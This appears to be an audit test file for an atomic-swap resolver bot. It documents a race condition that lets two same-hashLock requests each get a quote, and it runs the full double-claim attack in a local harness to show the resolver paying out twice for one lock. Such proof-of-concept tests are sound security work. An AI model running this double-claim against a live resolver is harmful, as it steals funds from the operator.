// CRITICAL — the resolver's "refuses reused hash locks" guard is a check-then-act race.
//
// src/resolver/bot.mjs onRequest():
//   if (usedHashLocks.has(r.hashLock)) return ...;          // (1) check
//   const screened = await risk.check(r.userEvm);           // (2) await  <-- window
//   const [{...}, av] = await Promise.all([prices, available]); //    await  <-- window
//   ... await makeQuote(...) ...
//   mine[r.id] = {...}; usedHashLocks.add(r.hashLock);      // (3) act
//
// Two REQUESTs that carry the SAME hashLock but different event ids (different board keys) both
// pass (1) before either reaches (3), so the resolver issues TWO firm quotes for one secret. The
// inventory check at (2)/available() is likewise computed concurrently on the full balance, so both
// quotes pass it too.
//
// Consequence: both quotes are SELLs for the same userIce / amount / hashLock. The user makes ONE
// ROOT lock. findUserLock() (and TAKE) match that single lock for BOTH quote entries, so the
// resolver locks its tokens TWICE for the user. The user claims both token locks (revealing the one
// secret) and the resolver can only claim the single ROOT lock once: it pays out 2x tokens and
// receives 1x ROOT. Direct, unbounded loss (one extra `maxRoot` worth of tokens per duplicated
// hash lock; repeatable).
import { test } from "node:test";
import assert from "node:assert/strict";
import { setup, newSecret, iceAddress, ROOT, ETH, until, sleep } from "./harness.mjs";

test("CRITICAL: concurrent same-hashLock requests get two quotes; resolver locks tokens twice for one ROOT lock", async () => {
  const env = await setup();
  try {
    const userIce = await iceAddress("cc11".repeat(16));
    const userEvm = env.evm.accounts[2];
    const { secret, hashLock } = newSecret();
    const rootAmount = 100n * ROOT;

    // Widen the await window so the race is deterministic in the test (any real network latency does
    // the same in production; the bug is the missing reservation before the awaits).
    env.ice.state.latencyMs = 60;

    // Two requests, same hashLock, different board keys (so distinct event ids and no per-key limit).
    const a = await env.request({ side: "sell", rootAmount, userIce, userEvm, hashLock });
    const b = await env.request({ side: "sell", rootAmount, userIce, userEvm, hashLock });

    assert.ok(await until(() => (env.quotes.get(a.request.id)?.length && env.quotes.get(b.request.id)?.length), 8000),
      "both requests were quoted despite sharing a hash lock");
    env.ice.state.latencyMs = 0;
    const q1 = env.quotes.get(a.request.id)[0];
    const q2 = env.quotes.get(b.request.id)[0];
    const tokenAmount = BigInt(q1.tokenAmount);
    assert.equal(q1.hashLock, q2.hashLock, "both quotes carry the same hash lock");

    // The user makes ONE ROOT lock to the resolver (final, long, matching the quotes).
    const lockId = env.ice.addLock({
      sender: userIce, recipient: env.resolverIce, amount: rootAmount, hashLock,
      expiryHeight: env.ice.state.height + 4000, createdHeight: env.ice.state.height - 5,
    });
    // Tell the resolver about it via TAKE for BOTH quotes (same lock id).
    await env.take(a.boardSecret, a.request, q1, lockId);
    await env.take(b.boardSecret, b.request, q2, lockId);

    const before = await env.evm.balance(env.resolverEvm);
    // Drive the swap: the resolver should lock EVM tokens for the user — once per entry.
    for (let i = 0; i < 8; i++) { await env.resolver.tick(); await sleep(150); }

    const myLocks = await env.evm.locks({ sender: env.resolverEvm, recipient: userEvm });
    const open = myLocks.filter((l) => l.hashLock.slice(2) === hashLock);
    assert.equal(open.length, 2, `resolver made two token locks for one ROOT lock (made ${open.length})`);

    // Complete the theft: the user claims BOTH token locks (reveals the one secret) and takes the
    // ROOT once. The resolver reads the secret and can only claim the single ROOT lock once.
    const { evmClaim } = await import("../../src/evm.mjs");
    const userClients = (await import("../../src/evm.mjs")).evmClients({ chainId: 31337, rpcUrl: env.evm.url, privateKey: (await import("./harness.mjs")).hardhatKey(2) });
    for (const l of open) await evmClaim(userClients, env.evm.escrow.address, l.lockId, `0x${secret}`);
    for (let i = 0; i < 6; i++) { await env.resolver.tick(); await sleep(150); }

    const after = await env.evm.balance(env.resolverEvm);
    const paidOut = before - after; // token (ETH) the resolver parted with, minus gas is ~ 2x tokenAmount
    const rootReceived = env.ice.balance(env.resolverIce); // started at 100000 ROOT
    const rootGained = rootReceived - 100_000n * ROOT;

    console.log(`paid out ~${paidOut} wei of ETH (2x tokenAmount = ${2n * tokenAmount}); ROOT gained ${rootGained} (one lock = ${rootAmount})`);
    assert.ok(paidOut >= 2n * tokenAmount, "resolver paid out two token locks");
    // The resolver only ever received ONE ROOT lock's worth (the small shortfall is the IceRoot
    // claim fee it paid). It is NOT anywhere near the 2x ROOT it would need to break even.
    assert.ok(rootGained > rootAmount - ROOT && rootGained <= rootAmount, "resolver received exactly one ROOT lock (minus the claim fee)");
    assert.ok(rootGained < 2n * rootAmount - rootAmount, "resolver did NOT receive two ROOT locks");
    // Net loss to the resolver: ~one full tokenAmount of ETH, with no ROOT behind it.
  } finally {
    await env.close();
  }
});
